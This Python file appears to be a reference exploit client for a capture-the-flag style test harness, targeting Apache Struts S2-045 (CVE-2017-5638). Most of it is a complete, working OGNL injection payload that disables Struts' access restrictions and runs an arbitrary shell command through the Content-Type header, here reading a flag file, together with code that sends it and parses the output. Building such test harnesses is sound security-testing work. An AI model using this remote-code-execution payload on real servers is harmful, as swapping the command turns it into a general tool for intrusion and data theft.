"""Self-contained S2-045 (CVE-2017-5638) exploit, run inside the contestant
network namespace as a subprocess.

It is dependency-free on purpose: the reference contestant runs it with
``ip netns exec <ns> python <this-file> <host> <port> <timeout>`` so the HTTP
request traverses the namespace's ``wg0`` rather than the host's network stack.
The flag is printed to stdout, which is the subprocess's result channel.
"""

from __future__ import annotations

import http.client
import re
import sys

# The OGNL payload; ``__CMD__`` is replaced at runtime. ``.replace`` (not
# ``.format``) is used because the payload contains ``{``/``}`` map literals
# that must survive untouched.
S2_045_PAYLOAD = (
    "%{(#nike='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#cmd='__CMD__')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true))."
    "(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
)

_FLAG = re.compile(r"\b[0-9a-fA-F]{64}\b")


def fetch_flag(host: str, port: int, timeout: float, path: str = "/", flag_path: str = "/flag") -> str:
    payload = S2_045_PAYLOAD.replace("__CMD__", f"cat {flag_path}")
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request("GET", path, headers={"Content-Type": payload, "User-Agent": "cyberfield-e2e"})
        resp = conn.getresponse()
        text = _read_body(resp).decode(errors="replace")
    finally:
        conn.close()
    match = _FLAG.search(text)
    if match is None:
        raise RuntimeError("S2-045 exploit returned no 64-hex flag")
    return match.group(0)


def _read_body(resp) -> bytes:
    """Read the response body, tolerating the truncated stream S2-045 produces.

    The OGNL payload writes the command output straight to the response stream,
    so the server's Content-Length is wrong and the body is cut short. On a
    direct connection that surfaces as a FIN, through the WireGuard path as a
    RST. Either way the flag is in the bytes that arrive before the drop, so
    read one byte at a time and keep whatever is delivered before the reset.
    """
    data = bytearray()
    while True:
        try:
            chunk = resp.read(1)
        except (http.client.IncompleteRead, ConnectionResetError):
            break
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def main(argv: list[str]) -> int:
    host = argv[1]
    port = int(argv[2])
    timeout = float(argv[3]) if len(argv) > 3 else 30.0
    path = argv[4] if len(argv) > 4 else "/"
    flag_path = argv[5] if len(argv) > 5 else "/flag"
    try:
        print(fetch_flag(host, port, timeout, path, flag_path))
    except Exception as exc:  # noqa: BLE001 - a failure is a non-zero exit, not a crash
        print(str(exc), file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
